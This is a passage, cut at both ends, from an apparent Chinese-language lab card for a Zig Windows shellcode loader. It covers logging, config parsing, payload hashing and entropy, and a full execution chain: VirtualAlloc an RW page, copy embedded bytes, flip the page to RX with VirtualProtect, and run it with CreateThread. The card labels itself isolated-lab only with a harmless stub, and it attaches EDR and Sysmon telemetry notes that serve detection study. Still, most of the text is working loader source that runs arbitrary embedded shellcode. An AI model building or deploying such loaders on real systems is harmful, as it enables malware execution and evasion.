    // 单条固定 4096 字节足够容纳 256 字符 msg/err 与 JSON 转义；溢出时提前返回不输出半行。
    var buf: [4096]u8 = undefined;
    var stream = std.io.fixedBufferStream(&buf);
    const w = stream.writer();
    const ts_ms = std.time.milliTimestamp();
    var ts_buf: [24]u8 = undefined;
    const ts = formatTimestamp(&ts_buf, ts_ms);
    // 先写固定字段，顺序与 D02 示例一致；字段值为字符串时统一走转义函数。
    w.print("{{\"ts\":\"{s}\",\"level\":\"{s}\",\"component\":\"{s}\",\"event\":", .{ ts, @tagName(level), component_name }) catch return;
    writeJsonString(w, event) catch return;
    // session_id 与 task_id 无上下文时固定写空字符串，不写 null。
    w.print(",\"session_id\":\"\",\"task_id\":\"\",\"rc\":{d},\"msg\":", .{rc}) catch return;
    writeJsonString(w, msg) catch return;
    // 可选字段仅在调用方提供时追加，保持日志精简且不输出 null 占位。
    if (err_text) |e| {
        w.writeAll(",\"err\":") catch return;
        writeJsonString(w, e) catch return;
    }
    if (bytes) |b| {
        w.print(",\"bytes\":{d}", .{b}) catch return;
    }
    if (duration_ms) |d| {
        w.print(",\"duration_ms\":{d}", .{@max(d, 0)}) catch return;
    }
    // 补齐对象结束与换行，保证每行可被 jq 独立解析。
    w.writeAll("}\n") catch return;
    // 日志只写 stderr，不落盘；与进程退出码对齐，便于在隔离靶场按时间对齐遥测。
    std.io.getStdErr().writeAll(stream.getWritten()) catch {};
}
```

条件：见卡头前提；`emitLog` 需 `stderr` 可写；时间戳由 `std.time.milliTimestamp()` 按 UTC 生成，日志级别过滤在序列化之前生效；本段不读取配置、不分配可执行页。

检测/噪声：日志写入 `stderr` 或重定向文件属于本地输出，不产生网络与注册表行为；消息内容仅含事件、计数与原因，不含载荷字节、绝对地址或凭据。

### 3. 环境变量读取与配置文件前置校验

本段负责运行期输入层：`getEnv` 用 `std.process.getEnvVarOwned` 读取 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`，未设置或空串返回 `null`；`readConfigText` 打开 `<CONFIG_FILE>` 并从文件路径读取最多 1 MiB 的 UTF-8 文本，在解析前拒绝 BOM、空文件与非法 UTF-8。显式指定的配置文件不存在归 `E_ARG`(1)，默认路径不存在返回 `null` 走默认值，访问被拒归 `E_PERM`(4)，超限或编码错误归 `E_JSON`(3)。

```zig
// loader.zig 第 3/8 段：环境变量读取与配置文件前置校验
// getEnv：读取 CSKF_* 环境变量，未设置或空串返回 null；输入变量名，返回 arena 管理的切片，失败归 E_INTERNAL。
fn getEnv(alloc: std.mem.Allocator, key: []const u8) LoaderError!?[]const u8 {
    // getEnvVarOwned 在 Windows 上完成 UTF-16 到 UTF-8 转换；变量不存在不是错误。
    const value = std.process.getEnvVarOwned(alloc, key) catch |err| switch (err) {
        error.EnvironmentVariableNotFound => return null,
        error.OutOfMemory => return error.OutOfMemory,
        else => return setErr(error.Internal, "E_INTERNAL", "environment read failed: {s}", .{@errorName(err)}),
    };
    // 空环境变量按 D02 视为未设置，避免覆盖 JSON 层或默认值。
    if (value.len == 0) return null;
    return value;
}

// readConfigText：读取 <CONFIG_FILE> 指向的 JSON 文件并做前置校验；显式路径缺失归 E_ARG，默认缺失返回 null。
// 返回 arena 中的 UTF-8 文本切片；超过 1 MiB、BOM、空文件或非法 UTF-8 归 E_JSON(3)。
fn readConfigText(alloc: std.mem.Allocator, path: []const u8, explicit: bool) LoaderError!?[]const u8 {
    // openFile 按当前工作目录解析相对路径；权限拒绝与不存在分开归类。
    const file = std.fs.cwd().openFile(path, .{}) catch |err| switch (err) {
        error.FileNotFound => {
            // 显式 --config/CSKF_CONFIG 缺失按 D02 第 3.2 节退出 1；默认路径缺失只记 WARN 后走默认值。
            if (explicit) return setErr(error.Arg, "E_ARG", "explicit config file not found", .{});
            return null;
        },
        error.AccessDenied => return setErr(error.Perm, "E_PERM", "config file access denied", .{}),
        else => return setErr(error.Arg, "E_ARG", "cannot open config file: {s}", .{@errorName(err)}),
    };
    defer file.close();
    // 先看 stat.size，再限长读入，避免对超大文件分配内存。
    const st = file.stat() catch |err|
        return setErr(error.Internal, "E_INTERNAL", "config stat failed: {s}", .{@errorName(err)});
    if (st.size > max_config_bytes)
        return setErr(error.Json, "E_JSON", "config exceeds 1 MiB", .{});
    // readToEndAlloc 上限比 1 MiB 多 1 字节，用于判断文件是否越界。
    const text = file.readToEndAlloc(alloc, max_config_bytes + 1) catch |err| switch (err) {
        error.FileTooBig => return setErr(error.Json, "E_JSON", "config exceeds 1 MiB", .{}),
        error.OutOfMemory => return error.OutOfMemory,
        else => return setErr(error.Internal, "E_INTERNAL", "config read failed: {s}", .{@errorName(err)}),
    };
    // 复验实际读入长度，防止 stat 与实际文件大小在读取期间变化。
    if (text.len > max_config_bytes)
        return setErr(error.Json, "E_JSON", "config exceeds 1 MiB", .{});
    // D02 拒绝 UTF-8 BOM，避免解析游标与首键名偏移；空文件按非法 JSON 处理。
    if (text.len >= 3 and text[0] == 0xEF and text[1] == 0xBB and text[2] == 0xBF)
        return setErr(error.Json, "E_JSON", "UTF-8 BOM not allowed", .{});
    if (text.len == 0)
        return setErr(error.Json, "E_JSON", "empty config file", .{});
    // 先做 UTF-8 合法性检查，再交给 std.json 做语法解析。
    if (!std.unicode.utf8ValidateSlice(text))
        return setErr(error.Json, "E_JSON", "config is not valid UTF-8", .{});
    return text;
}
```

条件：见卡头前提；默认 `./cskf.json` 不存在时返回 `null` 并记 WARN 继续；显式 `--config` 或非空 `CSKF_CONFIG` 不存在退出 1（`E_ARG`）；打开被拒退出 4（`E_PERM`）；超过 1 MiB、BOM、空文件、非法 UTF-8 退出 3（`E_JSON`）。`readConfigText` 只在当前工作目录或给定路径打开文件，不创建文件。

检测/噪声：仅在配置文件存在时产生一次读取；`CreateFileW`/`ReadFile`（或 Zig 标准库在 Windows 上的等价调用）作用于用户指定的配置路径，读取行为可能被文件访问审计或 EDR 文件读取遥测观测，Sysmon 11（`FileCreate`）只记录文件创建而不覆盖本次读取；不联网、不写注册表。

### 4. JSON 配置解析与四层合并

本段解析 `<CONFIG_FILE>` 的 JSON 对象并完成四层合并：`--log-level` > `CSKF_LOG_LEVEL` > JSON `log_level` > 默认 `INFO`。`applyJsonConfig` 只读取 `log_level`，未知字段累计数量；类型不符归 `E_VERIFY`(3)，枚举非法归 `E_ARG`(1)。`loadConfig` 先解析配置入口路径（`--config` > `CSKF_CONFIG` > `./cskf.json`），再按层合并并输出一条 `config.load` 与必要的 WARN，不打印配置原文、路径值或键名。

```zig
// loader.zig 第 4/8 段：JSON 配置解析与 D02 四层合并（命令行 > CSKF_* > JSON > 默认）
// applyJsonConfig：解析顶层对象，只读取 log_level 字段；未知字段累计数量，类型错误归 E_VERIFY，枚举非法归 E_ARG。
fn applyJsonConfig(alloc: std.mem.Allocator, text: []const u8, opts: *Options) LoaderError!void {
    // std.json 动态解析成 Value 树；duplicate_field_behavior=.@"error" 让重复键按 E_JSON 拒绝。
    var parsed = std.json.parseFromSlice(std.json.Value, alloc, text, .{
        .duplicate_field_behavior = .@"error",
    }) catch |err| switch (err) {
        error.OutOfMemory => return error.OutOfMemory,
        // 语法错误、尾随内容、重复键等都属于 E_JSON(3)。
        else => return setErr(error.Json, "E_JSON", "config JSON parse failed: {s}", .{@errorName(err)}),
    };
    defer parsed.deinit();
    // 配置必须为顶层 JSON 对象；数组、标量、null 都归 E_JSON。
    const obj = switch (parsed.value) {
        .object => |o| o,
        else => return setErr(error.Json, "E_JSON", "config top-level must be a JSON object", .{}),
    };
    // 遍历顶层键：log_level 须为字符串且为合法枚举；其余键只计数、不打印键名与值。
    var it = obj.iterator();
    while (it.next()) |entry| {
        const key = entry.key_ptr.*;
        if (std.mem.eql(u8, key, "log_level")) {
            // 字段存在但类型不是字符串时归 E_VERIFY，与 JSON 语法错误区分。
            const value = entry.value_ptr.*;
            const level_text = switch (value) {
                .string => |s| s,
                else => return setErr(error.Verify, "E_VERIFY", "log_level must be a string", .{}),
            };
            // 字符串内容须落在四个枚举值内，否则按参数校验失败退出 1。
            opts.json_log_level = parseLogLevel(level_text) orelse
                return setErr(error.Arg, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR", .{});
        } else {
            // 未知字段忽略；只累计数量，由 loadConfig 记一条 WARN。
            opts.unknown_fields += 1;
        }
    }
}

// loadConfig：按 D02 第 3.2 节合并四层配置：--log-level > CSKF_LOG_LEVEL > JSON log_level > INFO。
// 输入 arena 分配器与选项指针；失败已由 setErr 记录短码与原因，成功时设置 opts.log_level 与 g_log_level。
fn loadConfig(alloc: std.mem.Allocator, opts: *Options) LoaderError!void {
    // 1) 配置路径：命令行 --config 已在 parseArgs 标记 explicit；否则读 CSKF_CONFIG；再否则用默认 ./cskf.json。
    if (!opts.config_explicit) {
        const env_path = try getEnv(alloc, "CSKF_CONFIG");
        if (env_path) |p| {
            // 路径长度按 D02 path 类型限制 ≤260 字符。
            if (p.len == 0 or p.len > 260)
                return setErr(error.Arg, "E_ARG", "CSKF_CONFIG length must be 1..260", .{});
            opts.config_path = p;
            opts.config_explicit = true;
        }
    }
    // 校验最终配置路径长度；0 长度或超长都归参数错误。
    if (opts.config_path.len == 0 or opts.config_path.len > 260)
        return setErr(error.Arg, "E_ARG", "config path length must be 1..260", .{});
    // 2) 读取文件层：默认路径不存在时跳过；显式缺失、权限拒绝、超限与编码错误在此返回。
    const maybe_text = try readConfigText(alloc, opts.config_path, opts.config_explicit);
    if (maybe_text) |text| {
        try applyJsonConfig(alloc, text, opts);
    } else {
        opts.default_config_missing = true;
    }
    // 3) 环境变量层：只读取 CSKF_LOG_LEVEL；非法枚举按参数错误 E_ARG 处理，空串回退。
    const env_level_text = try getEnv(alloc, "CSKF_LOG_LEVEL");
    if (env_level_text) |v| {
        opts.env_log_level = parseLogLevel(v) orelse
            return setErr(error.Arg, "E_ARG", "CSKF_LOG_LEVEL must be DEBUG/INFO/WARN/ERROR", .{});
    }
    // 4) 按优先级取第一个非空层，最后回落到编译期默认 INFO。
    opts.log_level = opts.cli_log_level orelse opts.env_log_level orelse opts.json_log_level orelse .INFO;
    // 日志器阈值在合并完成后立即生效，后续 config.* 日志受该级别过滤。
    g_log_level = opts.log_level;
    // 5) 记录配置阶段结果：只写层级与计数，不输出文件内容、路径值或键名。
    emitLog(.INFO, "config.load", exit_ok, "config layer resolved", null, null, null);
    if (opts.default_config_missing)
        emitLog(.WARN, "config.default_missing", exit_ok, "default config missing; using defaults", null, null, null);
    if (opts.unknown_fields > 0)
        emitLog(.WARN, "config.unknown_fields", exit_ok, "unknown JSON fields ignored", null, null, null);
}
```

条件：见卡头前提；JSON 文件已通过第 3 段前置校验且 ≤1 MiB；重复键、语法错误、顶层非对象退出 3（`E_JSON`），`log_level` 非字符串退出 3（`E_VERIFY`），三层任一来源的枚举值非法退出 1（`E_ARG`）；空环境变量不覆盖已有层。

检测/噪声：本段只做内存解析与日志输出，除第 3 段的配置文件读取外无其他系统行为；`config.load`、`config.default_missing`、`config.unknown_fields` 仅含状态与计数，不泄露路径值、键名、配置内容。

### 5. 嵌入载荷边界、摘要与熵计算及只读自检

本段检查编译期嵌入的测试桩长度是否落在 1 B–16 MiB，并计算 SHA-256 前 4 字节（显示为 8 位十六进制）与字节分布香农熵（千分之一 bit/byte）。`runSelftest` 只读调用 `inspectPayload`，向 `stderr` 写 `selftest.payload`/`selftest.ok` 并向 `stdout` 打印可迁移摘要，明确 `no_memory_write=1`；它不调用任何 Win32 内存或线程 API，越界时返回 `E_ARG`(1)。

```zig
// loader.zig 第 5/8 段：嵌入载荷边界、SHA-256 前缀、香农熵与只读 --selftest
// PayloadInfo：只读载荷摘要：字节数、SHA-256 前 4 字节（日志显示 8 位十六进制）与香农熵（千分之一 bit/byte）。
const PayloadInfo = struct {
    length: usize,
    digest_prefix: [4]u8,
    entropy_milli: u32,
};

// entropyMilli：计算字节分布香农熵并四舍五入为毫单位；输入载荷切片，空输入返回 0。
fn entropyMilli(data: []const u8) u32 {
    if (data.len == 0) return 0;
    // 256 个桶统计字节频次，单次线性扫描，避免采样造成熵估计抖动。
    var counts = [_]u32{0} ** 256;
    for (data) |b| counts[b] += 1;
    // 逐桶按 H = -Σ p*log2(p) 累加；只计算出现过的字节。
    const total: f64 = @floatFromInt(data.len);
    var entropy: f64 = 0.0;
    for (counts) |c| {
        if (c == 0) continue;
        const p: f64 = @as(f64, @floatFromInt(c)) / total;
        entropy -= p * std.math.log2(p);
    }
    // 四舍五入到千分之一 bit/byte 并夹到非负，供日志与静态特征对照。
    const milli: i64 = @intFromFloat(entropy * 1000.0 + 0.5);
    return @intCast(@max(milli, 0));
}

// hexPrefix：把 4 字节摘要格式化为 8 位小写十六进制；输入摘要与输出缓冲，返回 8 字节切片。
fn hexPrefix(prefix: [4]u8, out: *[8]u8) []const u8 {
    const table = "0123456789abcdef";
    for (prefix, 0..) |b, i| {
        // 高半字节在前、低半字节在后，顺序与常见 `sha256[0:8]` 显示一致。
        out[i * 2] = table[b >> 4];
        out[i * 2 + 1] = table[b & 0x0f];
    }
    return out[0..];
}

// inspectPayload：校验编译期嵌入长度在 1 B–16 MiB，并计算摘要前缀与熵；越界归 E_ARG(1)。
fn inspectPayload() LoaderError!PayloadInfo {
    // @embedFile 在编译期已保证文件存在；运行期仍按 D02 第 2.4 节复核长度边界。
    if (sc.len < min_payload_bytes or sc.len > max_payload_bytes)
        return setErr(error.Arg, "E_ARG", "embedded payload length out of 1 B..16 MiB", .{});
    // SHA-256 用于日志脱敏摘要；完整 32 字节只在栈上短暂存在，不输出、不落盘。
    var digest: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(sc, &digest, .{});
    var info = PayloadInfo{
        .length = sc.len,
        .digest_prefix = undefined,
        .entropy_milli = entropyMilli(sc),
    };
    // 只保留前 4 字节对应 8 位十六进制，符合 D02 第 4.3 节载荷摘要脱敏规则。
    info.digest_prefix = digest[0..4].*;
    return info;
}

// runSelftest：只读自检，不调用 VirtualAlloc/VirtualProtect/CreateThread/WaitForSingleObject；输出摘要并返回。
fn runSelftest() LoaderError!void {
    const info = try inspectPayload();
    var hex_buf: [8]u8 = undefined;
    const hex = hexPrefix(info.digest_prefix, &hex_buf);
    // 格式化 selftest 摘要，msg 上限 256 字符，栈缓冲 160 字节足够。
    var msg_buf: [160]u8 = undefined;
    const msg: []const u8 = std.fmt.bufPrint(msg_buf[0..], "selftest payload len={d} sha256[0:8]={s} entropy_milli={d}", .{
        info.length, hex, info.entropy_milli,
    }) catch "selftest payload inspected";
    emitLog(.INFO, "selftest.payload", exit_ok, msg, null, info.length, null);
    // stdout 仅打印可迁移摘要，明确 no_memory_write=1 便于人工复核。
    const stdout = std.io.getStdOut().writer();
    stdout.print("selftest ok: len={d} sha256[0:8]={s} entropy_milli={d} no_memory_write=1\n", .{
        info.length, hex, info.entropy_milli,
    }) catch {};
    emitLog(.INFO, "selftest.ok", exit_ok, "read-only selftest finished; no Win32 memory call", null, null, null);
}
```

条件：见卡头前提；`--selftest` 需 `stdout`/`stderr` 可写；载荷长度超出 1 B–16 MiB 退出 1（`E_ARG`）；本段不分配内存页、不创建线程、不改页保护。

检测/噪声：只读计算与终端输出，无 Win32 内存/线程调用，不产生 Sysmon 1/8/10 之外的进程级事件；若脚本或调用方把 `stdout`/`stderr` 重定向到文件，属于测试环境自建的文件写入，不属于本程序行为。

### 6. Win32 分配、复制、改保护、建线程、等待与回收

本段把清单行的 Win32 调用拆成职责清晰的步骤函数：`winErr` 读取 LastError 并按 D02 分类；`allocPrivateRw` 申请 `MEM_COMMIT|MEM_RESERVE` 的 `PAGE_READWRITE` 私有页；`copyPayloadToPage` 用 `@memcpy` 写入嵌入字节；`protectPageRx` 把页翻为 `PAGE_EXECUTE_READ`；`createLoaderThread` 以页起始地址创建本进程线程；`waitAndReadExitCode` 用 `INFINITE` 等待并读取线程退出码；`releasePage` 在确认线程已退出或尚未启动后清零并 `VirtualFree`。失败分支返回对应 `LoaderError` 并已记录短码细节，清理失败只记 WARN 不覆盖主退出码。

```zig
// loader.zig 第 6/8 段：Win32 分配、复制、改保护、建线程、等待与回收
// winErr：读取调用后立即保存的 GetLastError 数值并按 D02 第 5 节归类；输入操作名，返回 LoaderError 并写入短码细节。
fn winErr(op: []const u8) LoaderError {
    // 必须在失败调用后立刻读取，避免后续日志/格式化覆盖线程 LastError（本函数在日志前调用）。
    const code = GetLastError();
    // 5=ACCESS_DENIED、6=INVALID_HANDLE 归权限；87=INVALID_PARAMETER 归参数；其余归内部错误。
    if (code == 5 or code == 6) {
        return setErr(error.Perm, "E_PERM", "{s} failed: win32 error {d}", .{ op, code });
    }
    if (code == 87) {
        return setErr(error.Arg, "E_ARG", "{s} failed: win32 error {d}", .{ op, code });
    }
    return setErr(error.Internal, "E_INTERNAL", "{s} failed: win32 error {d}", .{ op, code });
}

// allocPrivateRw：按清单行申请 MEM_COMMIT|MEM_RESERVE 的 PAGE_READWRITE 私有页；返回非空基址，失败按 LastError 归类。
// Zig 0.13 的 VirtualAlloc 第三参为 DWORD 标志位；Zig 0.14+/0.17 若改为打包结构标志则写作 .{ .MEM_COMMIT = true, .MEM_RESERVE = true }。
fn allocPrivateRw(len: usize) LoaderError!win.LPVOID {
    // 分配类型同时提交并预留，保护为 RW；返回 optional 指针，null 表示失败。
    const p = win.VirtualAlloc(null, len, win.MEM_COMMIT | win.MEM_RESERVE, win.PAGE_READWRITE) orelse {
        return winErr("VirtualAlloc");
    };
    emitLog(.INFO, "mem.alloc.rw", exit_ok, "MEM_PRIVATE RW page allocated", null, len, null);
    return p;
}

// copyPayloadToPage：把 @embedFile 字节复制到刚分配的 RW 页；输入目标基址，无返回值（长度已在 inspectPayload 校验）。
fn copyPayloadToPage(p: win.LPVOID) void {
    // 目标指针来自 VirtualAlloc，按 u8 视图切片后整段复制；源仍留在只读数据节，不做运行时解密。
    const dst = @as([*]u8, @ptrCast(p));
    @memcpy(dst[0..sc.len], sc);
    emitLog(.INFO, "mem.copy", exit_ok, "embedded payload copied into RW page", null, sc.len, null);
}

// protectPageRx：把页保护从 PAGE_READWRITE 翻为 PAGE_EXECUTE_READ；返回旧保护值，失败按 LastError 归类。
fn protectPageRx(p: win.LPVOID, len: usize) LoaderError!win.DWORD {
    // lpflOldProtect 必须指向可写 DWORD；返回 0 表示失败，随后立即读取 LastError。
    var old: win.DWORD = 0;
    if (win.VirtualProtect(p, len, win.PAGE_EXECUTE_READ, &old) == 0) {
        return winErr("VirtualProtect");
    }
    emitLog(.INFO, "mem.protect.rx", exit_ok, "page protection changed RW -> RX", null, len, null);
    return old;
}

// createLoaderThread：以页起始地址为入口创建本进程线程；输入可执行页基址，返回线程句柄，失败按 LastError 归类。
fn createLoaderThread(p: win.LPVOID) LoaderError!win.HANDLE {
    // CreateThread(NULL,0, addr, NULL, 0, NULL)：默认安全属性、默认栈、立即运行、不取线程 ID。
    const thread = win.CreateThread(null, 0, @ptrCast(@alignCast(p)), null, 0, null) orelse {
        return winErr("CreateThread");
    };
    emitLog(.INFO, "thread.create", exit_ok, "in-process thread created at RX page", null, null, null);
    return thread;
}

// waitAndReadExitCode：以 INFINITE 等待载荷线程退出并读取 32 位退出码；非零线程退出码只记日志，不改变加载器 rc。
// 输入线程句柄与开始时间（毫秒），无返回值；等待失败按 LastError 或 E_TIMEOUT 返回。
fn waitAndReadExitCode(thread: win.HANDLE, start_ms: i64) LoaderError!void {
    // WAIT_OBJECT_0 表示目标线程正常退出；FAILED 读取 LastError；其余状态按超时归类。
    const status = win.WaitForSingleObject(thread, win.INFINITE);
    switch (status) {
        .OBJECT_0 => {},
        .FAILED => return winErr("WaitForSingleObject"),
        else => return setErr(error.Timeout, "E_TIMEOUT", "WaitForSingleObject returned unexpected status", .{}),
    }
    // 读取线程退出码；测试桩 31 C0 C3 返回 0，非零值只写进 msg 供判读。
    var exit_code: win.DWORD = 0;
    var msg_buf: [96]u8 = undefined;
    const msg: []const u8 = if (win.GetExitCodeThread(thread, &exit_code) != 0)
        (std.fmt.bufPrint(msg_buf[0..], "thread exited (WAIT_OBJECT_0, exit_code={d})", .{exit_code}) catch "thread exited")
    else
        "thread exited (WAIT_OBJECT_0, exit_code unavailable)";
    // duration_ms 记录从 executeLocal 开始到线程退出的毫秒数，负数由 emitLog 夹到 0。
    emitLog(.INFO, "thread.wait", exit_ok, msg, null, null, std.time.milliTimestamp() - start_ms);
}

// releasePage：在确认线程已退出或尚未启动时清零并释放页；make_rw=true 时先把 RX 降回 RW 再清零。
// 清理失败只记 WARN，不覆盖主流程退出码；输入基址、长度与是否先改保护。
fn releasePage(p: win.LPVOID, len: usize, make_rw: bool) void {
    var zeroed = false;
    if (make_rw) {
        // RX 页不可写，清零前必须先降为 PAGE_READWRITE；保护切换失败时跳过清零。
        var old: win.DWORD = 0;
        if (win.VirtualProtect(p, len, win.PAGE_READWRITE, &old) != 0) {
            @memset(@as([*]u8, @ptrCast(p))[0..len], 0);
            zeroed = true;
        } else {
            emitLog(.WARN, "mem.protect.rw_failed", exit_net_internal, "VirtualProtect(RW) failed before zeroing", null, len, null);
        }
    } else {
        // 尚未改保护时页仍是 RW，可直接清零嵌入字节副本。
        @memset(@as([*]u8, @ptrCast(p))[0..len], 0);
        zeroed = true;
    }
    // MEM_RELEASE 要求 dwSize=0 且地址为分配基址；释放失败不影响进程退出码。
    if (win.VirtualFree(p, 0, win.MEM_RELEASE) == 0) {
        // 读取 LastError 后格式化 WARN，避免直接输出未处理错误值。
        const code = GetLastError();
        var msg_buf: [96]u8 = undefined;
        const msg: []const u8 = std.fmt.bufPrint(msg_buf[0..], "VirtualFree failed: win32 error {d}", .{code}) catch "VirtualFree failed";
        emitLog(.WARN, "mem.free_failed", exit_net_internal, msg, null, len, null);
    } else {
        // 成功释放时区分是否完成清零，供人工核对清理路径。
        const ok_msg: []const u8 = if (zeroed) "page zeroed and released" else "page released without zeroing";
        emitLog(.INFO, "mem.cleanup", exit_ok, ok_msg, null, len, null);
    }
}
```

条件：见卡头前提；执行路径另需当前进程允许提交并执行 `MEM_PRIVATE` 页、允许创建本进程线程且 `VirtualProtect` 改保护不被策略拒绝；`CreateThread` 与 `VirtualProtect` 失败按 LastError 归 `E_PERM`/`E_ARG`/`E_INTERNAL`，等待异常状态归 `E_TIMEOUT`(2)。

检测/噪声：`VirtualAlloc` 产生 `MEM_PRIVATE` 只读写页，`VirtualProtect` 把页从 `PAGE_READWRITE` 翻到 `PAGE_EXECUTE_READ`；`CreateThread` 在本进程创建线程（不是 `CreateRemoteThread`）；`VirtualFree` 释放前把 RX 降回 RW 并清零。上述调用可被 ETW-TI/内核内存遥测或内存扫描观测，普通 Sysmon 不覆盖页保护切换。

### 7. 本地执行链编排与用法输出

本段把第 6 段的步骤串成 `executeLocal`：先记录嵌入载荷摘要，再按 `VirtualAlloc → 复制 → VirtualProtect(RX) → CreateThread → WaitForSingleObject → 清理` 执行。每个阶段失败都按当前页状态选择释放路径：分配后保护失败用 RW 释放，建线程失败先降 RW 再释放，等待失败时不释放仍在执行的页；成功路径关闭线程句柄后降保护、清零并释放。`printUsage` 只打印用法与占位符边界，不读配置、不调用 Win32 API。

```zig
// loader.zig 第 7/8 段：本地执行链编排与用法输出
// executeLocal：按清单行执行分配→复制→RX→CreateThread→WaitForSingleObject→清理；失败分支保证不释放仍在运行的页。
// 输入无（长度与摘要来自 inspectPayload），无返回值；失败由 LoaderError 与 setErr 记录。
fn executeLocal() LoaderError!void {
    const info = try inspectPayload();
    var hex_buf: [8]u8 = undefined;
    const hex = hexPrefix(info.digest_prefix, &hex_buf);
    // 执行前只记录长度、摘要前缀与熵，不输出任何载荷字节。
    var meta_buf: [160]u8 = undefined;
    const meta: []const u8 = std.fmt.bufPrint(meta_buf[0..], "embedded payload len={d} sha256[0:8]={s} entropy_milli={d}", .{
        info.length, hex, info.entropy_milli,
    }) catch "embedded payload inspected";
    emitLog(.INFO, "payload.embedded", exit_ok, meta, null, info.length, null);

    // 记录链路起点，供 thread.wait 统计从分配到线程退出的耗时。
    const start_ms = std.time.milliTimestamp();
    // 1) 申请 RW 私有页；失败时尚未写入任何内容，直接返回。
    const page = try allocPrivateRw(sc.len);
    // 2) 把 @embedFile 字节复制进 RW 页，此时页不可执行。
    copyPayloadToPage(page);
    // 3) 改为 RX；失败时页仍为 RW，走 RW 释放路径。
    _ = protectPageRx(page, sc.len) catch |err| {
        releasePage(page, sc.len, false);
        return err;
    };
    // 4) 创建本进程线程；失败时页为 RX，需先降 RW 再清零释放。
    const thread = createLoaderThread(page) catch |err| {
        releasePage(page, sc.len, true);
        return err;
    };
    // 5) 等待线程退出；若等待失败，线程可能仍在执行，不能释放其代码页，仅关闭句柄让进程退出回收。
    waitAndReadExitCode(thread, start_ms) catch |err| {
        // 关闭句柄失败只忽略：线程仍可能运行，重点是阻止提前 VirtualFree。
        _ = win.CloseHandle(thread);
        emitLog(.WARN, "mem.cleanup_skipped", exit_net_internal, "wait failed; page left mapped until process exit", null, sc.len, null);
        return err;
    };
    // 6) 线程已退出：先关句柄，再降保护、清零并 VirtualFree；两者失败只记 WARN。
    if (win.CloseHandle(thread) == 0) {
        emitLog(.WARN, "handle.close_failed", exit_net_internal, "CloseHandle(thread) failed", null, null, null);
    }
    releasePage(page, sc.len, true);
}

// printUsage：向 stderr 打印本卡用法与占位符边界；无输入、无返回值，不读取配置也不触发 Win32 调用。
fn printUsage() void {
    // 直接写 stderr，不经过 JSONL 日志器，避免帮助文本被级别过滤或转义。
    const err_writer = std.io.getStdErr().writer();
    err_writer.writeAll(
        \\R-C2X-190 Zig shellcode loader (isolated lab only; self-made stub bytes)
        \\usage: loader.exe [options]
        \\  --config <path>         JSON config path (default ./cskf.json, <CONFIG_FILE>)
        \\  --log-level <level>     DEBUG/INFO/WARN/ERROR (default INFO, <LOG_LEVEL>)
        \\  --selftest              read-only payload inspection; no Win32 memory call
        \\  --help                  show this help and exit 0
        \\build-time placeholders: <SHELLCODE_BIN> (@embedFile), <OUT_EXE> (zig -femit-bin)
        \\
    ) catch {};
}
```

条件：见卡头前提；执行路径另需测试桩为有效 x64 代码并在返回前不触发访问违例；`--log-level` 等配置在进入本段前已合并；`releasePage` 只在页已分配且线程未运行或已退出时调用。

检测/噪声：成功路径依次产生 `payload.embedded`、`mem.alloc.rw`、`mem.copy`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`、`loader.ok` 日志，对应本进程私有页 RW→RX 翻转与一次线程创建/退出；等待失败路径产生 `mem.cleanup_skipped`，页保持映射直至进程退出。

### 8. 参数解析、错误映射、总控 run 与程序入口

本段实现命令行解析、错误到退出码的映射、总控 `run` 与入口 `main`。`parseArgs` 只认识 `--config`、`--log-level`、`--selftest`、`--help`，未知参数或缺值归 `E_ARG`(1)；`mapError` 把内部错误标签映射为 D02 退出码与短码；`run` 用 Arena 管理 args、环境变量与配置文本，`--help` 不读配置直接退出 0，`--selftest` 只做只读检查，正式路径进入 `executeLocal`；`main` 把 `run` 返回值透传为进程退出码。

```zig
// loader.zig 第 8/8 段：参数解析、错误映射、总控 run 与程序入口
// parseArgs：解析命令行开关；未知参数、缺值与非法日志级别归 E_ARG(1)。
fn parseArgs(args: []const [:0]u8, opts: *Options) LoaderError!void {
    // 从 argv[1] 开始扫描，每个带值开关自行消费下一个参数。
    var i: usize = 1;
    while (i < args.len) : (i += 1) {
        const a: []const u8 = args[i];
        // 三个布尔开关互不冲突，可同时出现；--help 仍会完成语法检查后再短路退出。
        if (std.mem.eql(u8, a, "--help") or std.mem.eql(u8, a, "-h")) {
            opts.help = true;
        } else if (std.mem.eql(u8, a, "--selftest")) {
            opts.selftest = true;
        } else if (std.mem.eql(u8, a, "--config")) {
            // --config 必须带一个值；显式标记使缺失文件按 E_ARG 而非回退默认。
            i += 1;
            if (i >= args.len) return setErr(error.Arg, "E_ARG", "--config requires a value", .{});
            opts.config_path = args[i];
            opts.config_explicit = true;
        } else if (std.mem.eql(u8, a, "--log-level")) {
            // CLI 级别优先级最高；非法值在参数阶段直接拒绝。
            i += 1;
            if (i >= args.len) return setErr(error.Arg, "E_ARG", "--log-level requires a value", .{});
            opts.cli_log_level = parseLogLevel(args[i]) orelse
                return setErr(error.Arg, "E_ARG", "--log-level must be DEBUG/INFO/WARN/ERROR", .{});
        } else {
            // 不接受位置参数与未知开关，避免把拼写错误默默忽略。
            return setErr(error.Arg, "E_ARG", "unknown command line argument", .{});
        }
    }
}

// mapError：把 LoaderError 映射为 D02 退出码与短码；OutOfMemory 归 E_INTERNAL(2)，其余按错误标签。
fn mapError(err: LoaderError) ErrorInfo {
    // 错误集标签与退出码一一对应；短码与 setErr 传入值保持一致。
    return switch (err) {
        error.Arg => .{ .code = exit_arg, .short = "E_ARG" },
        error.Json => .{ .code = exit_verify, .short = "E_JSON" },
        error.Verify => .{ .code = exit_verify, .short = "E_VERIFY" },
        error.Perm => .{ .code = exit_perm, .short = "E_PERM" },
        error.Timeout => .{ .code = exit_net_internal, .short = "E_TIMEOUT" },
        error.Internal, error.OutOfMemory => .{ .code = exit_net_internal, .short = "E_INTERNAL" },
    };
}

// run：主流程；--help 不读配置，--selftest 只做只读检查，正式路径执行本地加载链。
// 返回 D02 退出码；配置、参数、载荷与 Win32 失败均写 fatal JSONL 并返回对应 1–4。
fn run() u8 {
    // 使用 Arena 管理 args、环境变量与配置文本的短生命周期内存，函数返回时一次性释放。
    var arena_state = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_state.deinit();
    const alloc = arena_state.allocator();
    // 参数来自进程；无法读取时按内部错误兜底。
    const args = std.process.argsAlloc(alloc) catch {
        _ = setErr(error.Internal, "E_INTERNAL", "argsAlloc failed", .{});
